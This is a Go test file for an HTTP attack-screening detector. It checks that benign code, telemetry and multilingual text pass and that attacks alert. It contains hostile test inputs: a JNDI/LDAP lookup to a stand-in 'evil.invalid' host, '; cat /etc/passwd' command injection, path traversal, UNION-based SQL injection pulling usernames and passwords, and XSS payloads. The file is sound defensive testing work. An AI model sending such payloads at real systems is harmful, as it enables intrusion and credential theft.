//go:build minirehs_regions

package secvec

import (
	"net/url"
	"strings"
	"testing"

	"github.com/yaklang/minirehs/ragel"
)

func screenWorker(t *testing.T) (*HTTPFilter, HTTPMultiConfig, *HTTPRegionWorkspace) {
	t.Helper()
	f, err := DefaultHTTPFilter()
	if err != nil {
		t.Fatal(err)
	}
	cfg, err := DefaultHTTPScreenConfig()
	if err != nil {
		t.Fatal(err)
	}
	w := new(HTTPRegionWorkspace)
	t.Cleanup(func() { w.Close() })
	return f, cfg, w
}

func TestScreenDNSLabelPreservesRedirect(t *testing.T) {
	_, cfg, w := screenWorker(t)
	d, err := DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	for _, prefix := range []string{"/archive/", "/?next="} {
		for _, host := range []string{"assets.catalog.example", "3210177542.catalog.example", "localhost"} {
			raw := []byte("GET " + prefix + "https%3A%5C%5C" + host + "/file.png HTTP/1.1\r\nHost: app.example\r\n\r\n")
			a, err := d.DetectInto(raw, cfg, nil, w)
			if err != nil || !a.Alert || a.Incomplete || a.Review || a.Resolution != 0 || a.Attribution.Source != HTTPAlertConfirmation {
				t.Fatalf("%s%s alert=%v review=%v incomplete=%v source=%s err=%v", prefix, host, a.Alert, a.Review, a.Incomplete, a.Attribution.Source, err)
			}
		}
	}
}

func TestScreenCoverageAndReuse(t *testing.T) {
	f, cfg, w := screenWorker(t)
	request := func(value string) []byte {
		return []byte("GET /items?q=" + value + " HTTP/1.1\r\nHost: store.example\r\n\r\n")
	}
	long := strings.Repeat("a", 9000)
	raw := request(long + "%00b")
	old, err := f.FilterInto(raw, cfg, nil, w)
	if err != nil || !old.Incomplete {
		t.Fatal("legacy coverage changed", err)
	}
	got, err := f.ScreenInto(raw, cfg, nil, w)
	if err != nil || got.Incomplete || !got.Alert || got.Review || got.Signals&HTTPEncodedNUL == 0 || got.Regions.Refocused != 0 {
		t.Fatal("lost evidence past old limit", err)
	}
	old, err = f.FilterInto(raw, cfg, nil, w)
	if err != nil || !old.Incomplete || old.Signals != 0 {
		t.Fatal("screen state leaked", err)
	}
	for _, v := range []string{"one%C0two%C1end", "plain", "Espa%F1a"} {
		a, e := f.ScreenInto(request(v), cfg, nil, w)
		if e != nil || (a.Signals&HTTPRepeatedInvalidEncoding != 0) != (v == "one%C0two%C1end") {
			t.Fatalf("stale decoder result %s %d", v, a.Signals)
		}
	}
	raw = request(strings.Repeat("x=1&", 1200) + "rest%00")
	for _, limit := range []int{1024, 4096} {
		cfg.Limits.MaxRegions = limit
		a, e := f.ScreenInto(raw, cfg, nil, w)
		if e != nil || a.Incomplete != (limit == 1024) || !a.Alert && !a.Review || limit == 4096 && a.Signals&HTTPEncodedNUL == 0 {
			t.Fatal("region limit", limit, e)
		}
	}
	cfg.Limits.MaxBytes = 32
	a, e := f.ScreenInto(request(long), cfg, nil, w)
	if e != nil || !a.Incomplete || !a.Alert && !a.Review || a.Resolution != 0 {
		t.Fatal("omitted payload passed", e)
	}
}

func TestScreenProxyEntryBinding(t *testing.T) {
	f, cfg, w := screenWorker(t)
	const header = "POST /reports HTTP/1.1\r\nHost: collector.example.test\r\nContent-Type: application/json\r\n\r\n"
	const ok = `{"http_response_code":200,"network_changed":false,"protocol":"HTTPS","request_age_ms":1,"request_elapsed_ms":2,"sample_rate":1,"server_ip":"127.0.0.1:8080","status":"ok","url":"https://a.example.test/","was_proxied":true}`
	const aborted = `{"network_changed":false,"protocol":"","request_age_ms":1,"request_elapsed_ms":2,"sample_rate":1,"server_ip":"","status":"aborted","url":"https://a.example.test/","was_proxied":false,"failure_data":{"custom_error":"net::ERR_ABORTED"}}`
	check := func(entries string, accept bool) {
		t.Helper()
		raw := []byte(header + `{"entries":[` + entries + `],"reporter":"chrome"}`)
		if len(raw) > 16<<10 {
			t.Fatal("fixture exceeded the body budget")
		}
		r, e := f.ScreenInto(raw, cfg, nil, w)
		if e != nil || r.Incomplete || (r.Resolution == HTTPResolvedProxy) != accept || accept && (r.Signals != HTTPProxyReport || r.Alert || r.Review) {
			t.Fatalf("entries=%d accept=%t flags=%#x resolution=%d incomplete=%t err=%v", strings.Count(entries, `"status"`), accept, r.Signals, r.Resolution, r.Incomplete, e)
		}
	}
	for _, n := range []int{16, 17, 32, 64, 65, 1} {
		check(strings.Repeat(aborted+",", n-1)+ok, n <= 64)
	}
	// An entry cannot supply its neighbor's missing field or error.
	base := strings.Repeat(aborted+",", 17)
	check(base+strings.Replace(aborted, `"status":"aborted",`, "", 1)+","+ok, false)
	check(base+strings.Replace(aborted, `"failure_data":`, `"failure_data":{"custom_error":"net::ERR_ABORTED"},"failure_data":`, 1)+","+ok, false)
	check(base+ok+","+strings.Replace(ok, ":8080", ":8181", 1), false)
	check(base+ok, true)
}

func TestScreenProxyRequiresCompleteReport(t *testing.T) {
	f, cfg, w := screenWorker(t)
	const header = "POST /reports HTTP/1.1\r\nHost: collector.example.org\r\nContent-Type: application/json\r\n\r\n"
	const entry = `{"http_response_code":200,"network_changed":false,"protocol":"HTTPS","request_age_ms":840,"request_elapsed_ms":204,"sample_rate":0.1,"server_ip":"127.0.0.1:8080","status":"ok","url":"https://shop.example.org/","was_proxied":true}`
	const failure = `{"failure_data":{"custom_error":"net::ERR_ABORTED"},"network_changed":false,"protocol":"","request_age_ms":840,"request_elapsed_ms":204,"sample_rate":1,"server_ip":"","status":"aborted","url":"https://shop.example.org/","was_proxied":false}`
	const single = `{"entries":[` + entry + `],"reporter":"chrome"}`
	const mixed = `{"entries":[` + failure + "," + entry + `],"reporter":"chrome"}`
	const host = "shop.example.org/"
	const list = host + "metrics?categories=a%7Cb%7cc&rank=5"
	const versions = host + "metrics?rank=5&apps=Red%252FBlue%3B2.1%7cWeb%2520View%3B12.4.0.1&lang=en"
	for _, report := range []string{single, mixed, strings.Replace(single, host, list, 1), strings.Replace(single, host, versions, 1)} {
		a, e := f.ScreenInto([]byte(header+report), cfg, nil, w)
		if e != nil || a.Alert || a.Review || a.Resolution != HTTPResolvedProxy || a.Signals != HTTPProxyReport {
			t.Fatalf("expected complete report: %v %v %d %d %v", a.Alert, a.Review, a.Resolution, a.Signals, e)
		}
	}
	base, e := f.FilterInto([]byte(header+single), cfg, nil, w)
	if e != nil || !base.Review || base.Resolution != 0 {
		t.Fatal("legacy proxy changed")
	}
	for i, body := range []string{
		strings.Replace(single, host, "shop%7Corg.example/metrics?a=b", 1),
		strings.Replace(single, host, host+"a%7Cb?key=x", 1),
		strings.Replace(single, host, host+"a?key%7Cfoo=x", 1),
		strings.Replace(single, host, host+"a?x=1&k%7Ch=2", 1),
		strings.Replace(single, host, host+"a?key=x%257Cy", 1),
		strings.Replace(single, host, host+"a?key=x%7Cy%3C", 1),
		strings.Replace(single, host, host+"a?key=x%7Cy%0a", 1),
		strings.Replace(single, host, host+"a?key=x|y", 1),
		strings.Replace(single, host, list+"#fragment", 1),
		strings.Replace(single, host, strings.Replace(versions, ".0.1", "..1", 1), 1),
		strings.Replace(single, host, strings.Replace(versions, "%252F", "%252F%252F", 1), 1),
		strings.Replace(single, host, strings.Replace(versions, "%2520", "%253C", 1), 1),
		strings.Replace(single, host, strings.Replace(versions, "%2520", "%252520", 1), 1),
		strings.Replace(single, host, strings.Replace(versions, "%7c", "%257c", 1), 1),
		strings.Replace(single, host, versions+"&extra=%2520", 1),
		strings.Replace(single, host, versions+"&other=https://b.example.org/", 1),
		strings.Replace(single, host, versions+"&other=%2F%2Fexample.org", 1),
		strings.Replace(single, `"reporter":`, `"extra":null,"reporter":`, 1),
		strings.Replace(single, `"entries":`, `"entries":[],"entries":`, 1),
		single + "garbage",
		strings.Replace(single, `"status":`, `"status":"ok","status":`, 1),
		strings.Replace(single, `"sample_rate":0.1`, `"sample_rate":"0.1"`, 1),
		strings.Replace(single, `"HTTPS"`, `"other"`, 1),
		strings.Replace(single, "shop.example.org", "127.0.0.1", 1),
		strings.Replace(mixed, "net::ERR_ABORTED", "net::ERR_INVALID_CHUNKED_ENCODING", 1),
		strings.Replace(mixed, `"aborted"`, `"ok"`, 1),
		strings.Replace(mixed, ":8080", ":0", 1),
		strings.TrimSuffix(single, "}"),
	} {
		a, e := f.ScreenInto([]byte(header+body), cfg, nil, w)
		if e != nil || a.Resolution != 0 || !a.Alert && !a.Review {
			t.Fatalf("bad report %d was passed: flags=%d resolution=%d err=%v", i, a.Signals, a.Resolution, e)
		}
	}
	cfg.Limits.MaxRegions = 3
	a, e := f.ScreenInto([]byte(header+single), cfg, nil, w)
	if e != nil || !a.Incomplete || !a.Alert && !a.Review || a.Resolution != 0 {
		t.Fatal("incomplete telemetry accepted")
	}
}

func TestScreenClosedService(t *testing.T) {
	f, cfg, w := screenWorker(t)
	req := func(path string) []byte { return []byte("GET " + path + " HTTP/1.1\r\nHost: service.example\r\n\r\n") }
	train := func(n int) *HTTPProfile {
		b, e := NewHTTPProfileBuilder(2, 16, 2)
		if e != nil {
			t.Fatal(e)
		}
		for i := 0; i < n; i++ {
			if e = b.ObserveTrusted(req("/order?id=3000&lang=fr"), cfg, w); e != nil {
				t.Fatal(e)
			}
		}
		p, e := b.Freeze()
		if e != nil {
			t.Fatal(e)
		}
		return p
	}
	if _, e := train(1).ClosedService(); e == nil {
		t.Fatal("accepted sparse profile")
	}
	open := train(3)
	p, e := open.ClosedService()
	if e != nil {
		t.Fatal(e)
	}
	for path, signal := range map[string]HTTPContextFlags{
		"/order?id=9876&lang=en":         0,
		"/order?id=12345&lang=fr":        HTTPUnexpectedLength,
		"/order?id=abcd&lang=en":         HTTPUnexpectedType,
		"/other?id=1234":                 HTTPUnknownRoute,
		"/order?id=1234&kind=en":         HTTPUnknownField,
		"/order?id=1234":                 HTTPUnexpectedFieldCount,
		"/order?id=1234&lang=en&lang=de": HTTPUnexpectedFieldCount,
	} {
		a, e := f.ScreenInto(req(path), cfg, p, w)
		if e != nil || a.Review || a.Alert != (signal != 0) || a.PolicyViolation != signal {
			t.Fatalf("%s: violation %d alert %v err %v", path, a.PolicyViolation, a.Alert, e)
		}
	}
	a, e := f.ScreenInto(req("/other"), cfg, open, w)
	if e != nil || a.PolicyViolation != 0 || a.Alert || !a.Review {
		t.Fatal("mutated advisory profile")
	}
	a, e = f.FilterInto(req("/other"), cfg, p, w)
	if e != nil || a.Alert || !a.Review {
		t.Fatal("legacy policy changed")
	}
	cfg.Limits.MaxRegions = 1
	a, e = f.ScreenInto(req("/order?id=1234&lang=en"), cfg, p, w)
	if e != nil || !a.Incomplete || a.PolicyViolation != 0 || !a.Alert && !a.Review {
		t.Fatal("incomplete count enforced")
	}
}

func TestScreenLocalEvidence(t *testing.T) {
	f, cfg, w := screenWorker(t)
	req := func(q string) []byte { return []byte("GET /shop?" + q + " HTTP/1.1\r\nHost: store.example\r\n\r\n") }
	for _, params := range []string{"href=javascript:void(0)&x=a%00b", "x=a%00b&href=javascript:void(0)", strings.Repeat("color=red&", 80) + "file=../../etc/passwd"} {
		a, e := f.ScreenInto(req(params), cfg, nil, w)
		if e != nil || !a.Alert || a.Review || a.Resolution != 0 {
			t.Fatal("lost independent evidence", e)
		}
	}
	for _, body := range []string{"name=%27+delete+from+items", "q=abc%27%20delete%20from%20items"} {
		a, e := f.ScreenInto(req(body), cfg, nil, w)
		if e != nil || !a.Alert || a.Review {
			t.Fatal("quoted mutation missed", body, e)
		}
	}
	cfg.Selection = ragel.RegionSelection{MaxK: 1}
	a, e := f.ScreenInto(req("href=javascript:void(0)&name=other"), cfg, nil, w)
	if e != nil || !a.Incomplete || !a.Review && !a.Alert || a.Resolution != 0 {
		t.Fatal("capped K passed")
	}
}

func scanRegionContext(t *testing.T, p *ragel.Program, e *payloadRulesEngine, opts ragel.StreamOptions, field httpParamRef, meta *httpFieldMeta, base *PVec2x, slot *httpValueSlot, initDelta bool) ragel.ChainPositions {
	t.Helper()
	rs, err := p.NewRegionScanner()
	if err != nil {
		t.Fatal(err)
	}
	defer rs.Close()
	var pos ragel.ChainPositions
	if err := rs.BeginOptionsOutputs(0, opts, ragel.RegionLimits{}, func(out ragel.RegionOutput) {
		st := out.BorrowStats()
		acts := out.Actions()
		if initDelta && st != nil {
			slot.vector.delta(st, acts)
		}
		if st != nil {
			slot.context(field, meta, out, st, acts, e, base)
		}
		pos, _ = acts.ChainPositions(ragel.TrackDecoded)
	}); err != nil {
		t.Fatal(err)
	}
	if ok, err := rs.Push(0, []byte(field.value)); !ok || err != nil {
		t.Fatalf("push %v: ok=%v err=%v", field.value, ok, err)
	}
	if _, err := rs.Finish(); err != nil {
		t.Fatal(err)
	}
	return pos
}

func TestScreenDecodedMarkupPair(t *testing.T) {
	// Exercise the span and track guards with inert form controls.
	// Supply the pooled features separately so the test does not depend
	// on a particular classifier or execute any script.
	const start = `"></label>`
	one := url.PathEscape(start + `<input type="text">`)
	pair := one + strings.Repeat("x", 72) + one
	e := getRulesEngine()
	for _, p := range []*ragel.Program{e.prog, e.prog.PureGoView()} {
		for _, tc := range []struct {
			raw  string
			loc  ParamLocation
			meta httpFieldMeta
			want bool
		}{
			{pair, LocQuery, httpFieldMeta{}, true},
			{one, LocQuery, httpFieldMeta{}, false},
			{pair, LocBody, httpFieldMeta{container: httpJSON}, true},
			{pair, LocBody, httpFieldMeta{container: httpForm}, true},
			{pair, LocBody, httpFieldMeta{}, false},
			{pair, LocPath, httpFieldMeta{}, false},
			{pair, LocCookie, httpFieldMeta{}, false},
			{pair, LocQuery, httpFieldMeta{truncated: true}, false},
			{pair, LocQuery, httpFieldMeta{identifier: true}, false},
			{pair, LocQuery, httpFieldMeta{invalidEscapes: 1}, false},
			{start + `<input type="text">` + pair, LocQuery, httpFieldMeta{}, false},
		} {
			opts := summaryStreamOptions(e, len(tc.raw))
			opts.CollectChainPositions = true
			var v httpValueSlot
			for _, d := range []int{DimPrimXSSTagDOM, DimPrimXSSEventProto, Dim2xSubXSSBreakout} {
				v.vector[d] = 1
			}
			field := httpParamRef{loc: tc.loc, value: tc.raw}
			pos := scanRegionContext(t, p, e, opts, field, &tc.meta, &PVec2x{}, &v, true)
			if v.markupPair != tc.want {
				t.Fatalf("%s %d bytes: pair=%v want %v, positions=%+v", tc.loc, len(tc.raw), v.markupPair, tc.want, pos)
			}
			if !tc.want {
				continue
			}
			v.markupPair = false
			scanRegionContext(t, p, e, opts, field, &tc.meta, &PVec2x{Dim2xSuppressSourceCode: 1}, &v, false)
			if v.markupPair {
				t.Fatal("code treated as a scalar")
			}
			opts.CollectChainPositions = false
			scanRegionContext(t, p, e, opts, field, &tc.meta, &PVec2x{}, &v, false)
			if v.markupPair {
				t.Fatal("missing positions treated as disjoint")
			}
		}
	}
}

func TestScreenResolutionRequiresIsolatedCues(t *testing.T) {
	// Use the normal lane capture path with controlled primitives to
	// isolate context policy from changes in the fitted tree thresholds.
	eng := getRulesEngine()
	capture := func(loc ParamLocation, name, raw string, dims ...int) httpValueSlot {
		t.Helper()
		var v httpValueSlot
		for _, d := range dims {
			v.vector[d] = 1
		}
		scanRegionContext(t, eng.prog, eng, ragel.StreamOptions{CollectMorphology: true, EnableInlineDecode: true}, httpParamRef{loc: loc, name: name, value: raw}, &httpFieldMeta{}, &PVec2x{}, &v, false)
		return v
	}
	const link = "p%3Dhttps%3A%2F%2Fdocs.example%2Fhelp%26lang%3Den"
	url := []int{Dim2xSubOpenRedirect, DimPrimSSRFNetScheme, DimValueDecodedURL, DimValueDecodedPairs}
	if got := capture(LocCookie, "preferences", link, url...); got.resolution != HTTPResolvedMetadataURL {
		t.Fatal("nested URL unresolved")
	}
	for _, key := range []string{"next", "Redirect_URI", "return_url", "callback"} {
		if got := capture(LocQuery, key, link, url...); got.resolution != 0 {
			t.Fatal("resolved navigation target", key)
		}
	}
	for _, d := range []int{DimValueMixed, DimPrimSQLDML, Dim2xSubSQLiUnionStack, DimPrimPathTraversal, Dim2xSubURLAuthorityRisk} {
		if got := capture(LocCookie, "preferences", link, append(url, d)...); got.resolution != 0 {
			t.Fatal("ignored second cue", d)
		}
	}
	for _, raw := range []string{"javascript:void(0)more", "javascript:void(0);other", "javascript:void(0)%00", "javascript:other"} {
		if got := capture(LocBody, "href", raw, DimPrimXSSEventProto); got.resolution != 0 {
			t.Fatal("mistook an arbitrary prefix for a constant")
		}
	}
	if got := capture(LocBody, "href", "javascript:void(0);", DimPrimXSSEventProto); got.resolution != HTTPResolvedInertLink {
		t.Fatal("constant link")
	}
	const item = `theme=blue&href=javascript%3Avoid%280%29`
	for _, x := range []struct {
		value string
		ok    bool
	}{
		{`"` + item + `%3B"`, true},
		{`"` + item + `"`, true},
		{`"` + item + `%22`, false},
		{`"` + item + `%3Bother"`, false},
		{`"` + item + `%253B"`, false},
		{`"` + item + `%00"`, false},
		{`"href=javascript%3Aother&` + item + `"`, false},
	} {
		got := capture(LocCookie, "prefs", x.value, DimPrimXSSEventProto, DimValueDecodedPairs)
		if (got.resolution == HTTPResolvedInertLink) != x.ok {
			t.Errorf("quoted link %q, got %v", x.value, got.resolution)
		}
	}
	array := []int{DimPrimDeserMagic, Dim2xSubDeserPHPPy}
	if got := capture(LocCookie, "view", "a%3A1%3A%7Bi%3A0%3Bi%3A5%3B%7D", array...); got.resolution != HTTPResolvedPreference {
		t.Fatal("numeric array")
	}
	if got := capture(LocCookie, "view", "a%3A1%3A%7Bi%3A0%3Bs%3A3%3A%22abc%22%3B%7D", array...); got.resolution != 0 {
		t.Fatal("non-numeric array")
	}
	if got := capture(LocQuery, "title", "A%20long%20title%20%7C%20Reading%20list", Dim2xSubCMDiUnix); got.resolution != HTTPResolvedTitle {
		t.Fatal("page title")
	}
	if got := capture(LocQuery, "title", "A%20long%20title%20%7C%20Reading%20list", Dim2xSubCMDiUnix, Dim2xSubSQLiTimeError); !got.passive || got.resolution != 0 {
		t.Fatal("two families should still require verification")
	}
	if got := capture(LocCookie, "analytics", "alpha.beta.123", Dim2xSubURLAuthorityRisk, DimValueURLSafe); !got.passive || got.resolution != 0 {
		t.Fatal("ambiguous identifier should require verification")
	}
}

func TestScreenGroupStorageAlternatingRequests(t *testing.T) {
	f, cfg, w := screenWorker(t)
	query := func(n int) []byte {
		return []byte("GET /items?" + strings.Repeat("id=123&", n) + "q=one HTTP/1.1\r\nHost: store.example\r\n\r\n")
	}
	small := query(1)
	medium := query(130)
	for _, n := range []int{1400, 4200, 1400} {
		a, err := f.ScreenInto(query(n), cfg, nil, w)
		if err != nil || a.Incomplete != (n > cfg.Limits.MaxRegions) || a.Incomplete && !a.Review && !a.Alert {
			t.Fatal(n, a.Incomplete, err)
		}
		if w.largeGroups == nil || len(w.largeGroups) != 0 {
			t.Fatal("large request storage retained input")
		}
		m, err := f.ScreenInto(medium, cfg, nil, w)
		if err != nil || m.Incomplete || w.mediumGroups == nil || len(w.mediumGroups) != 0 || len(w.largeGroups) != 0 {
			t.Fatal("stale state in medium request", err)
		}
		b, err := f.FilterInto(small, cfg, nil, w)
		if err != nil || b.Incomplete || b.Review || b.Alert || w.short.refs != nil || w.views.short != nil || w.short.first != [httpShortGroupLimit]uint8{} || len(w.mediumGroups) != 0 || len(w.largeGroups) != 0 {
			t.Fatal("stale state in legacy request", err)
		}
	}
}

func TestScreenMixedDirectionText(t *testing.T) {
	f, cfg, w := screenWorker(t)
	const address = "العربية 1\u200e2/3\u200f4 المدينة"
	req := func(key, text, tail string) []byte {
		return []byte("GET /items?" + key + "=" + url.QueryEscape(text) + tail + " HTTP/1.1\r\n\r\n")
	}
	raw := req("q", address, "")
	legacy, err := f.FilterInto(raw, cfg, nil, w)
	if err != nil || legacy.Signals&HTTPEncodedPath == 0 {
		t.Fatal("legacy path evidence", legacy.Signals, err)
	}
	r, err := f.ScreenInto(raw, cfg, nil, w)
	if err != nil || r.Incomplete || r.Alert || r.Review || r.Signals != 0 {
		t.Fatal("ordinary address", r.Signals, r.Alert, r.Review, err)
	}
	for i, raw := range [][]byte{
		req("redirect_uri", address, ""),
		req("q", address+"../file", ""),
		req("q", strings.ReplaceAll(address, "\u200e", "\u202e"), ""),
		req("q", address, "&p=%00"),
	} {
		r, err := f.ScreenInto(raw, cfg, nil, w)
		if err != nil || !r.Alert || r.Signals&(HTTPEncodedNUL|HTTPEncodedPath) == 0 {
			t.Errorf("lost evidence %d signals=%d err=%v", i, r.Signals, err)
		}
	}
}

func TestScreenLatinLettersAndControlOrigins(t *testing.T) {
	f, cfg, w := screenWorker(t)
	const words = "Kočka čte večerní noviny"
	request := func(k, s, tail string) []byte {
		return []byte("GET /catalog?" + k + "=" + url.QueryEscape(s) + tail + " HTTP/1.1\r\nHost: library.example\r\n\r\n")
	}
	legacy, err := f.FilterInto(request("title", words, ""), cfg, nil, w)
	if err != nil || legacy.Signals&HTTPUnusualEncoding == 0 {
		t.Fatal("legacy projection changed", err, legacy.Signals)
	}
	for _, s := range []string{words, "Kočka čte večerní noviny.", "Kniha o kočkách a kočárech"} {
		r, err := f.ScreenInto(request("title", s, ""), cfg, nil, w)
		if err != nil || r.Alert || r.Review || r.Incomplete || r.Signals != 0 {
			t.Errorf("title %q: %+v %t %t %v", s, r.Signals, r.Alert, r.Review, err)
		}
	}
	for _, item := range []struct{ k, s string }{
		{"url", words}, {"title", words + "\r"}, {"title", words + "\n"},
		{"title", words + "Ċ"}, {"title", words + "/a"}, {"title", words + ": abc"},
		{"title", "č.č."}, {"title", words + "\u200e2\u200f"},
	} {
		r, err := f.ScreenInto(request(item.k, item.s, ""), cfg, nil, w)
		if err != nil || !r.Alert && !r.Review || r.Signals&(HTTPEncodedPath|HTTPUnusualEncoding) == 0 {
			t.Errorf("lost control evidence %q: %d %v", item.s, r.Signals, err)
		}
	}
	r, err := f.ScreenInto(request("title", words, "&id=%00"), cfg, nil, w)
	if err != nil || !r.Alert || r.Signals&HTTPEncodedNUL == 0 {
		t.Fatal("lost evidence on another field", r.Signals, err)
	}
}

func TestScreenSQLPartialChain(t *testing.T) {
	f, cfg, w := screenWorker(t)
	cfg.DisableSparseActive = true
	request := func(v string) []byte {
		return []byte("POST / HTTP/1.1\r\nContent-Type: application/json\r\n\r\n{\"title\":\"" + v + "\"}")
	}
	for _, v := range []string{"alpha and beta", "red or green", "select sleep(1)", "alpha and sleep(1)", "alpha and updatexml(1)"} {
		raw := request(v)
		old, err := f.FilterInto(raw, cfg, nil, w)
		if err != nil || len(old.Regions.Fields) != 1 {
			t.Fatal("legacy field", err)
		}
		x := old.Regions.Fields[0].Vector
		r, err := f.ScreenInto(raw, cfg, nil, w)
		if err != nil || len(r.Regions.Fields) != 1 || r.Regions.Refocused != 0 {
			t.Fatal("screen field", err)
		}
		y := r.Regions.Fields[0].Vector
		for _, d := range []int{DimPrimSQLFunc, Dim2xSubSQLiTimeError} {
			want := x[d]
			if !strings.Contains(v, "(") {
				want = 0
			}
			if x[d] == 0 || y[d] != want {
				t.Errorf("%q d=%d old=%v screen=%v", v, d, x[d], y[d])
			}
		}
	}
}

func TestScreenLiteralPlusByLocation(t *testing.T) {
	_, cfg, w := screenWorker(t)
	cfg.Selection = ragel.RegionSelection{MaxK: 16}
	const value = "first+second%2Btail+end"
	for _, tc := range []struct {
		prefix, suffix string
		form, inferred bool
	}{
		{"GET /?tag=", " HTTP/1.1\r\n\r\n", true, false},
		{"POST / HTTP/1.1\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\ntag=", "", true, false},
		{"GET / HTTP/1.1\r\nCookie: tag=", "\r\n\r\n", false, true},
		{"POST / HTTP/1.1\r\nContent-Type: application/json\r\n\r\n" + `{"tag":"`, `"}`, false, false},
	} {
		// Capture all values, including those below the filter's risk gate.
		for _, screen := range []bool{true, false, true} {
			w.context.screen, w.context.decodeBytes = screen, cfg.MaxDecodeBytes
			w.values.active = true
			r, err := EmbedHTTPMultiInto([]byte(tc.prefix+value+tc.suffix), cfg, w)
			if err != nil || len(r.Regions.Fields) != 1 || len(w.values.slots) != 1 {
				t.Fatal(tc.prefix, err, len(r.Regions.Fields))
			}
			v := w.values.slots[0].vector
			// Raw '+' becomes a form space once. The escaped plus
			// remains data on every track, including the legacy view.
			if v[DimValueDecoded] != 1 || (v[DimValuePlus] > 0) == tc.form || (v[DimValueSpace] > 0) != tc.form ||
				(v[DimValueSpace]+v[DimValueSpaceDelta] > .01) != (tc.form || tc.inferred || !screen) {
				t.Errorf("input %q screen=%v plus=%g space=%g delta=%g", tc.prefix, screen, v[DimValuePlus], v[DimValueSpace], v[DimValueSpaceDelta])
			}
		}
	}
}

func TestScreenCodeAndDocGenreProvenance(t *testing.T) {
	f, cfg, w := screenWorker(t)
	d, err := DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	const (
		jsBundle = "/******/ \t\t\tfunction getDefault() { return module['default']; } :\n" +
			"/******/ \t\t\tfunction getModuleExports() { return module; };\n" +
			"/******/ \t\t\t__webpack_require__.d(getter, 'a', getter);\n" +
			"/******/ \t\t\treturn getter;\n"
		sqlMigration = "CREATE TABLE IF NOT EXISTS tenant_events_2 (\n" +
			"    event_id BIGSERIAL PRIMARY KEY,\n" +
			"    org_id VARCHAR(64) NOT NULL,\n" +
			"    actor_id VARCHAR(64) NOT NULL,\n" +
			"    event_type VARCHAR(128) NOT NULL,\n" +
			"    created_at TIMESTAMPTZ NOT NULL DEFAULT NOW(),\n" +
			"    payload_json JSONB NOT NULL DEFAULT '{}'::jsonb\n" +
			");\nCREATE INDEX IF NOT EXISTS idx_tenant_events_2_org ON tenant_events_2 (org_id, created_at DESC);\n"
		goSource = "package dbm\n\nimport (\n\t\"context\"\n\t\"fmt\"\n)\n\n" +
			"func QuerySchema(ctx context.Context) error {\n\tif err := check(); err != nil {\n\t\treturn fmt.Errorf(\"schema %w\", err)\n\t}\n\treturn nil\n}\n"
	)

	makeQuery := func(v, extra string) []byte {
		return []byte("GET /api/v1/items?q=" + url.QueryEscape(v) + extra + " HTTP/1.1\r\nHost: api.example\r\n\r\n")
	}
	makeForm := func(v string) []byte {
		return []byte("POST /api/v1/items HTTP/1.1\r\nHost: api.example\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\ndata=" + url.QueryEscape(v))
	}
	makeCookie := func(v, extra string) []byte {
		return []byte("GET /app HTTP/1.1\r\nHost: app.example\r\nCookie: ctx=" + url.QueryEscape(v) + extra + "\r\n\r\n")
	}

	for name, raw := range map[string][]byte{
		"js_query":   makeQuery(jsBundle, "&page=1"),
		"js_form":    makeForm(jsBundle),
		"js_cookie":  makeCookie(jsBundle, "; theme=light"),
		"ddl_cookie": makeCookie(sqlMigration, "; theme=light"),
		"go_query":   makeQuery(goSource, "&page=1"),
		"go_form":    makeForm(goSource),
	} {
		got, err := d.DetectInto(raw, cfg, nil, w)
		if err != nil || got.Incomplete || got.Alert || got.Review {
			t.Fatalf("%s: expected clean pass, got alert=%v review=%v incomplete=%v err=%v", name, got.Alert, got.Review, got.Incomplete, err)
		}
	}

	// FilterInto (legacy non-screen path) must preserve its original behavior.
	if legacy, err := f.FilterInto(makeQuery(jsBundle, "&page=1"), cfg, nil, w); err != nil || !legacy.Alert || legacy.Attribution.Source != HTTPAlertValue {
		t.Fatalf("FilterInto regression: alert=%v src=%s err=%v", legacy.Alert, legacy.Attribution.Source, err)
	}

	// Adjacent adversarial counterexamples: unfenced exploits smuggled into code/DDL,
	// outer-JSON XSS polyglots, or a second malicious sibling must still alert.
	polyglot := `{"comment_body":"<img+src=\"//\r\n);//\"\"><div>x\r\n});var+BX+=+window.BX;window.BX+=+function(node,+bCache){};function+__MobileAppList(test){alert(document.domain);};//</div>","notify":false}`
	for name, raw := range map[string][]byte{
		"js_plus_xss":         makeQuery(jsBundle+"\n<script>alert(1)</script>", ""),
		"js_plus_cmd":         makeQuery(jsBundle+"\n; cat /etc/passwd", ""),
		"ddl_plus_union":      makeCookie(sqlMigration+"' UNION SELECT username,password FROM users--", ""),
		"go_plus_jndi":        makeForm(goSource + "\n${jndi:ldap://evil.invalid/a}"),
		"json_polyglot":       makeQuery(polyglot, ""),
		"sibling_sqli":        makeQuery(jsBundle, "&id=1%27+OR+%271%27%3D%271"),
		"sibling_cookie_sqli": makeCookie(sqlMigration, "; sid=1%27+OR+%271%27%3D%271"),
		"sibling_query_null":  makeQuery(sqlMigration, "&sid=%00"),
	} {
		got, err := d.DetectInto(raw, cfg, nil, w)
		if err != nil || !got.Alert || got.Review {
			t.Fatalf("%s: expected corroborated alert, got alert=%v review=%v src=%s err=%v", name, got.Alert, got.Review, got.Attribution.Source, err)
		}
	}
}
